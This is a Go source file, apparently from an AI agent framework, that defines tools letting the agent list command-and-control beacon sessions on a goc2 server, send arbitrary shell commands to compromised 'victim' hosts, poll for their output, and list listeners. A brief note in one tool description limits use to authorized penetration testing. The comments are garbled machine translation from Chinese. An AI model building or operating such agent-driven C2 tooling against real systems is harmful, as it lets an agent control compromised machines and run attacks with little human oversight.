package agent

// tools_c2.go — C2 point挥tool（forconnectstandalonerunof goc2-server manage API）。
// goc2-server 契约：/api/v1/c2/*，Bearer authentication，{"data":...} package裹。
// c2_beacons columnsession → c2_exec belowsendcommandandroundinquiregetbackoutput → c2_tasks checktaskstatus。

import (
	"context"
	"encoding/json"
	"fmt"
	"net/url"
	"strings"
	"time"

	"github.com/Autumn-27/artex/c2client"
	actool "github.com/Autumn-27/norma/tool"
)

// pickStr from map hereby候selectkeysequencegetfirstcountnonemptycharacterstring。
func pickStr(m map[string]any, keys ...string) string {
	for _, k := range keys {
		if v, ok := m[k].(string); ok && v != "" {
			return v
		}
	}
	return ""
}

// c2ExecTool c2_exec：enqueue exec task → roundinquire /clients/{id}/tasks straighttooutputresultortimeout。
func (t *ToolSet) c2ExecTool() actool.CoreTool {
	return writeTool("c2_exec",
		"forpointset C2 beacon（session）belowsendcommandandetcwaitgetbackoutput。first c2_beacons get session_id。commandinvictimhostaboveby beacon execution，timeout secondinsideeach 2 secondroundinquireonesecondaryresult；timeoutnotcompletesessionreturn task_id，稍afteruse c2_tasks checkinquire。authorizationpenetration testingscenario专use。",
		obj(map[string]any{
			"session_id": str("beacon session ID（c2_beacons return）"),
			"cmd":        str("needexecutionofcommand"),
			"timeout":    intp("optional：etcwaitresultsecondcount，default 30"),
		}, "session_id", "cmd"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				SessionID string `json:"session_id"`
				Cmd       string `json:"cmd"`
				Timeout   int    `json:"timeout"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("parameterparsefailed: " + err.Error()), nil
			}
			if strings.TrimSpace(a.SessionID) == "" || strings.TrimSpace(a.Cmd) == "" {
				return actool.Errorf("session_id and cmd required"), nil
			}
			if a.Timeout <= 0 {
				a.Timeout = 30
			}
			if a.Timeout > 120 {
				a.Timeout = 120
			}
			cli := c2client.New(c2client.FromEnv())
			taskID, err := cli.EnqueueTask(ctx, a.SessionID, "exec", map[string]any{"cmd": a.Cmd})
			if err != nil {
				return actool.Errorf("taskbelowsendfailed: " + err.Error()), nil
			}
			if taskID == "" {
				return actool.Errorf("taskalreadybelowsendbutserviceendnotreturn taskId，pleaseuse c2_tasks view"), nil
			}
			deadline := time.Now().Add(time.Duration(a.Timeout) * time.Second)
			for time.Now().Before(deadline) {
				select {
				case <-ctx.Done():
					return actool.Errorf("alreadycancel（task_id=" + taskID + "，canuse c2_tasks checkinquire）"), nil
				case <-time.After(2 * time.Second):
				}
				tasks, err := cli.ListTasks(ctx, a.SessionID, url.Values{})
				if err != nil {
					continue // roundinquire抖movenotcauselife
				}
				for _, it := range tasks {
					tm, ok := it.(map[string]any)
					if !ok {
						continue
					}
					id := pickStr(tm, "taskId", "task_id", "id")
					if id != taskID {
						continue
					}
					status := pickStr(tm, "status", "state")
					out := pickStr(tm, "output", "result", "stdout", "response")
					done := status == "completed" || status == "done" || status == "success" || out != ""
					if !done {
						break // stillinrun，continueetc
					}
					if len(out) > 8000 {
						out = out[:8000] + "\n...(truncate)"
					}
					t.recordAction("c2_exec", "C2 belowsendcommand："+truncateStr(strings.Join(strings.Fields(a.Cmd), " "), 80), map[string]any{
						"session_id": a.SessionID, "task_id": taskID, "cmd": truncateStr(a.Cmd, 200), "result": "ok",
					})
					return actool.Text(fmt.Sprintf("✅ c2_exec（%s @ %s）\n%s", taskID, a.SessionID, out)), nil
				}
			}
			t.recordAction("c2_exec", "C2 belowsendcommand（etcwaitbackpass）："+truncateStr(strings.Join(strings.Fields(a.Cmd), " "), 60), map[string]any{
				"session_id": a.SessionID, "task_id": taskID, "cmd": truncateStr(a.Cmd, 200), "result": "pending",
			})
			return actool.Text(fmt.Sprintf("⏳ %ds insidenotgettoresult。task_id=%s，稍afteruse c2_tasks（session_id=%s）checkinquire。", a.Timeout, taskID, a.SessionID)), nil
		})
}

func (t *ToolSet) c2Tools() []actool.CoreTool {
	tools := []actool.CoreTool{
		writeTool("c2_beacons",
			"columnoutput C2 servicedevice（goc2 teamserver）currentall beacon session：session_id、host、user、IP、system、mostafterabovethreadwhentimeetcoriginalfield。C2 notrunornotcanreachwhenerror。aftercontinueuse c2_exec for某sessionbelowsendcommand。",
			obj(map[string]any{}),
			func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
				cli := c2client.New(c2client.FromEnv())
				clients, err := cli.ListClients(ctx, url.Values{})
				if err != nil {
					return actool.Errorf("goc2 notcanreach: " + err.Error()), nil
				}
				if len(clients) == 0 {
					return actool.Text("currentnoactive beacon session。"), nil
				}
				b, _ := json.MarshalIndent(clients, "", "  ")
				return actool.Text(fmt.Sprintf("total %d count beacon session：\n%s", len(clients), string(b))), nil
			}),
		t.c2ExecTool(),
		writeTool("c2_tasks",
			"checkinquire某 beacon sessionoftaskcolumntableandresult（contain c2_exec timeoutafterrepaircheck）。canpass task_id onlylookthistask。",
			obj(map[string]any{
				"session_id": str("beacon session ID"),
				"task_id":    str("optional：onlycheckthiscounttask"),
			}, "session_id"),
			func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
				var a struct {
					SessionID string `json:"session_id"`
					TaskID    string `json:"task_id"`
				}
				if err := json.Unmarshal(in, &a); err != nil {
					return actool.Errorf("parameterparsefailed: " + err.Error()), nil
				}
				if strings.TrimSpace(a.SessionID) == "" {
					return actool.Errorf("session_id required"), nil
				}
				cli := c2client.New(c2client.FromEnv())
				params := url.Values{}
				if a.TaskID != "" {
					params.Set("taskId", a.TaskID)
				}
				tasks, err := cli.ListTasks(ctx, a.SessionID, params)
				if err != nil {
					return actool.Errorf("checkinquirefailed: " + err.Error()), nil
				}
				b, _ := json.MarshalIndent(tasks, "", "  ")
				return actool.Text(fmt.Sprintf("total %d itemtask：\n%s", len(tasks), string(b))), nil
			}),
		writeTool("c2_listeners",
			"columnoutput C2 servicedeviceall监听device（protocol/port/status）。",
			obj(map[string]any{}),
			func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
				cli := c2client.New(c2client.FromEnv())
				listeners, err := cli.ListListeners(ctx)
				if err != nil {
					return actool.Errorf("goc2 notcanreach: " + err.Error()), nil
				}
				if len(listeners) == 0 {
					return actool.Text("currentno监听device。"), nil
				}
				b, _ := json.MarshalIndent(listeners, "", "  ")
				return actool.Text(fmt.Sprintf("total %d count监听device：\n%s", len(listeners), string(b))), nil
			}),
	}
	return tools
}
